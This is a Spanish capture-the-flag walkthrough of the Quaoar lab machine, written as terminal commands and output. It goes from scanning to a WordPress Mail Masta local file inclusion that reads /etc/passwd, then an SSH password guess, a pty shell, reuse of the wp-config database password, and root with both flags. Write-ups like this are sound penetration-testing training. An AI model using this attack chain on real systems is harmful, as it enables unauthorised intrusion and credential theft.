Con un primer escaneo observamos varios puertos abiertos:

	root@kali:~# nmap -p- 172.31.255.121
	Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-19 22:31 CET
	Nmap scan report for 172.31.255.121
	Host is up (0.00045s latency).
	Not shown: 65526 closed ports
	PORT    STATE SERVICE
	22/tcp  open  ssh
	53/tcp  open  domain
	80/tcp  open  http
	110/tcp open  pop3
	139/tcp open  netbios-ssn
	143/tcp open  imap
	445/tcp open  microsoft-ds
	993/tcp open  imaps
	995/tcp open  pop3s
	MAC Address: 08:00:27:B3:4F:03 (Oracle VirtualBox virtual NIC)
	root@kali:~# nmap -A 172.31.255.121
	Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-19 22:31 CET
	Nmap scan report for 172.31.255.121
	Host is up (0.00062s latency).
	Not shown: 991 closed ports
	PORT    STATE SERVICE     VERSION
	22/tcp  open  ssh         OpenSSH 5.9p1 Debian 5ubuntu1 (Ubuntu Linux; protocol 2.0)
	| ssh-hostkey: 
	|   1024 d0:0a:61:d5:d0:3a:38:c2:67:c3:c3:42:8f:ae:ab:e5 (DSA)
	|   2048 bc:e0:3b:ef:97:99:9a:8b:9e:96:cf:02:cd:f1:5e:dc (RSA)
	|_  256 8c:73:46:83:98:8f:0d:f7:f5:c8:e4:58:68:0f:80:75 (ECDSA)
	53/tcp  open  domain      ISC BIND 9.8.1-P1
	| dns-nsid: 
	|_  bind.version: 9.8.1-P1
	80/tcp  open  http        Apache httpd 2.2.22 ((Ubuntu))
	| http-robots.txt: 1 disallowed entry 
	|_Hackers
	|_http-server-header: Apache/2.2.22 (Ubuntu)
	|_http-title: Site doesn't have a title (text/html).
	110/tcp open  pop3?
	|_ssl-date: 2018-11-19T21:34:22+00:00; 0s from scanner time.
	139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
	143/tcp open  imap        Dovecot imapd
	445/tcp open  netbios-ssn Samba smbd 3.6.3 (workgroup: WORKGROUP)
	993/tcp open  ssl/imaps?
	|_ssl-date: 2018-11-19T21:33:54+00:00; 0s from scanner time.
	995/tcp open  ssl/pop3s?
	MAC Address: 08:00:27:B3:4F:03 (Oracle VirtualBox virtual NIC)
	Device type: general purpose
	Running: Linux 2.6.X|3.X
	OS CPE: cpe:/o:linux:linux_kernel:2.6 cpe:/o:linux:linux_kernel:3
	OS details: Linux 2.6.32 - 3.5
	Network Distance: 1 hop
	Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

	Host script results:
	|_clock-skew: mean: 1h15m00s, deviation: 2h30m00s, median: 0s
	|_nbstat: NetBIOS name: QUAOAR, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
	| smb-os-discovery: 
	|   OS: Unix (Samba 3.6.3)
	|   NetBIOS computer name: 
	|   Workgroup: WORKGROUP\x00
	|_  System time: 2018-11-19T16:33:53-05:00
	| smb-security-mode: 
	|   account_used: guest
	|   authentication_level: user
	|   challenge_response: supported
	|_  message_signing: disabled (dangerous, but default)
	|_smb2-time: Protocol negotiation failed (SMB2)


Con dirhunt no encontramos ninguna directorio interesante:

	root@kali:~# dirhunt http://172.31.255.121
	Welcome to Dirhunt v0.6.0 using Python 3.6.7
	[200] http://172.31.255.121/  (Blank page)
	    Index file found: index.html
	▏ Finished after 2 seconds
	No interesting files detected ¯\_(ツ)_/¯

Revisando el fichero robots.txt encontramos otro directorio mas, un wordpress:

	http://172.31.255.121/robots.txt
	Disallow: Hackers
	Allow: /wordpress/
	   ____                              
	#  /___ \_   _  __ _  ___   __ _ _ __ 
	# //  / / | | |/ _` |/ _ \ / _` | '__|
	#/ \_/ /| |_| | (_| | (_) | (_| | |   
	#\___,_\ \__,_|\__,_|\___/ \__,_|_|   
		                            


Escanemos wordpress y encontramos varias vulnerabilidades:

	root@kali:~# wpscan --url http://172.31.255.121/wordpress/
	 | [!] 2 vulnerabilities identified:
	 |
	 | [!] Title: Mail Masta 1.0 - Unauthenticated Local File Inclusion (LFI)
	 |     References:
	 |      - https://wpvulndb.com/vulnerabilities/8609
	 |      - https://www.exploit-db.com/exploits/40290/
	 |      - https://cxsecurity.com/issue/WLB-2016080220
	 |
	 | [!] Title: Mail Masta 1.0 - Multiple SQL Injection
	 |     References:
	 |      - https://wpvulndb.com/vulnerabilities/8740
	 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-6095
	 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-6096
	 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-6097
	 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-6098
	 |      - https://github.com/hamkovic/Mail-Masta-Wordpress-Plugin
	 |

Intentamos de explotar la vulnerabilidad del plugin mail masta: https://www.exploit-db.com/exploits/40290/

	http://172.31.255.121/wordpress/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=/etc/passwd
        root:x:0:0:root:/root:...... wpadmin:x:1001:1001::/home/wpadmin:/bin/sh 

	 
En el fichero passwd aparece un usuario wpadmin, intentamos entrar via SSH con el password "wpadmin":

	root@kali:~# ssh wpadmin@172.31.255.121
	The authenticity of host '172.31.255.121 (172.31.255.121)' can't be established.
	ECDSA key fingerprint is SHA256:+ODdJgfptUyyVzKI9wDm804SlXxzmb4/BiKsHCnHGeg.
	Are you sure you want to continue connecting (yes/no)? yes
	Warning: Permanently added '172.31.255.121' (ECDSA) to the list of known hosts.
	wpadmin@172.31.255.121's password: 
	Welcome to Ubuntu 12.04 LTS (GNU/Linux 3.2.0-23-generic-pae i686)
	 * Documentation:  https://help.ubuntu.com/
	  System information as of Mon Nov 19 17:21:49 EST 2018

	  System load:  0.0               Processes:             98
	  Usage of /:   29.8% of 7.21GB   Users logged in:       0
	  Memory usage: 33%               IP address for eth0:   172.31.255.121
	  Swap usage:   0%                IP address for virbr0: 192.168.122.1

	  Graph this data and manage this system at https://landscape.canonical.com/

	New release '14.04.5 LTS' available.
	Run 'do-release-upgrade' to upgrade to it.


	The programs included with the Ubuntu system are free software;
	the exact distribution terms for each program are described in the
	individual files in /usr/share/doc/*/copyright.

	Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
	applicable law.

	Last login: Sat Oct 22 23:03:05 2016 from 192.168.1.26

Estamos dentro del sistema, verificamos si tenemos permisos de sudo:

	$ sudo -l
	sudo: unable to resolve host Quaoar
	[sudo] password for wpadmin: 
	Sorry, user wpadmin may not run sudo on Quaoar.

Encontramos una flag:

	$ ls -liath
	total 12K
	    22 drwxr-xr-x 3 root    root    4.0K Oct 24  2016 ..
	406408 drwxr-xr-x 2 root    root    4.0K Oct 22  2016 .
	406409 -rw-r--r-- 1 wpadmin wpadmin   33 Oct 22  2016 flag.txt
	$ cat flag.txt
	2bafe61f03117ac66a73c3c514de796e


Buscamos archivos con SUID, pero parece que no encontramos nada interesante:

	$  find / -perm -u=s -type f 2>/dev/null 
	/bin/mount
	/bin/ping6
	/bin/su
	/bin/umount
	/bin/ping
	/bin/fusermount
	/sbin/mount.cifs
	/usr/bin/sudo
	/usr/bin/at
	/usr/bin/newgrp
	/usr/bin/chsh
	/usr/bin/lppasswd
	/usr/bin/chfn
	/usr/bin/pkexec
	/usr/bin/traceroute6.iputils
	/usr/bin/sudoedit
	/usr/bin/passwd
	/usr/bin/gpasswd
	/usr/bin/mtr
	/usr/bin/procmail
	/usr/lib/pt_chown
	/usr/lib/dbus-1.0/dbus-daemon-launch-helper
	/usr/lib/vmware-tools/bin32/vmware-user-suid-wrapper
	/usr/lib/vmware-tools/bin64/vmware-user-suid-wrapper
	/usr/lib/authbind/helper
	/usr/lib/policykit-1/polkit-agent-helper-1
	/usr/lib/openssh/ssh-keysign
	/usr/lib/eject/dmcrypt-get-device
	/usr/sbin/uuidd
	/usr/sbin/pppd

Ejecutamos una shell de python:

	$ echo "import pty; pty.spawn('/bin/bash')" > /tmp/asdf.py
	$ python /tmp/asdf.py

Encontramos un password de mysql en el fichero de configuración de wordpress:

	wpadmin@Quaoar:/var/www/wordpress$ cat wp-config.php
	/** MySQL database password */
	define('DB_PASSWORD', 'rootpassword!');

Probamos de acceder como root con el password que hemos encontrado anteriormente:

	wpadmin@Quaoar:/var/www/wordpress$ su -
	Password: 
	root@Quaoar:~# ls
	flag.txt  vmware-tools-distrib

Ya podemos leer el contenido de la flag de root:

	root@Quaoar:~# cat flag.txt 
	8e3f9ec016e3598c5eec11fd3d73f6fb

